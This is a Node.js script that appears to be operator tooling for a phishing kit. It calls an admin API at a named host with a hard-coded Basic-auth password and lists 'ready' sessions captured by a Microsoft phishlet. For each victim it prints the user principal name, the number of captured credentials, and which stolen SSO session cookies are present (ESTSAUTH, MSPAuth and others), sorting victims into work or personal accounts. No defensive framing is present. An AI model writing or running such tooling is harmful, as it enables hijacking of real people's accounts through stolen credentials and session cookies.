'use strict';
// Summarise the latest cookie jar of each READY session: which SSO/identity
// cookies exist, and whether this looks like a work/school (AAD ESTSAUTH) or a
// personal MSA (MSPAuth/RPSSecAuth) capture.
const BASIC = 'Basic ' + Buffer.from('admin:Mathebulalungile!1').toString('base64');
(async () => {
  const all = await (await fetch('https://admin.cloudcrn.live/api/sessions.json', { headers: { authorization: BASIC } })).json();
  const ready = all.filter((s) => s.ready && s.phishlet === 'microsoft').sort((a, b) => b.last_seen - a.last_seen);
  console.log('ready microsoft:', ready.length);
  for (const s of ready) {
    let names = [];
    try {
      const d = await (await fetch('https://admin.cloudcrn.live/api/session/' + encodeURIComponent(s.id), { headers: { authorization: BASIC } })).json();
      names = ((d.latestCookies && d.latestCookies.cookies) || []).map((c) => c.name);
    } catch (e) { names = ['ERR']; }
    const has = (p) => names.filter((n) => n.toLowerCase().includes(p));
    const flags = [];
    if (has('estsauth').length) flags.push('ESTSAUTH');
    if (has('estsauthpersistent').length) flags.push('ESTSAUTHPERSISTENT');
    if (has('msauth').length) flags.push('msauth');
    if (has('mspauth').length) flags.push('MSPAuth');
    if (has('rpsssecauth').length) flags.push('RPSSecAuth');
    if (has('estsauthflowtoken').length) flags.push('FlowToken');
    if (has('sapisid').length) flags.push('SAPISID');
    if (names.some((n) => /outlook\.office|OWA|olk|outlook\.cloud|exchange/i.test(n))) flags.push('owa');
    console.log(`${s.id}  upn=${s.upn || '-'}  creds=${s.creds_count} ck=${names.length}  [${flags.join(' ')}]`);
  }
})().catch((e) => { console.error(e); process.exit(1); });
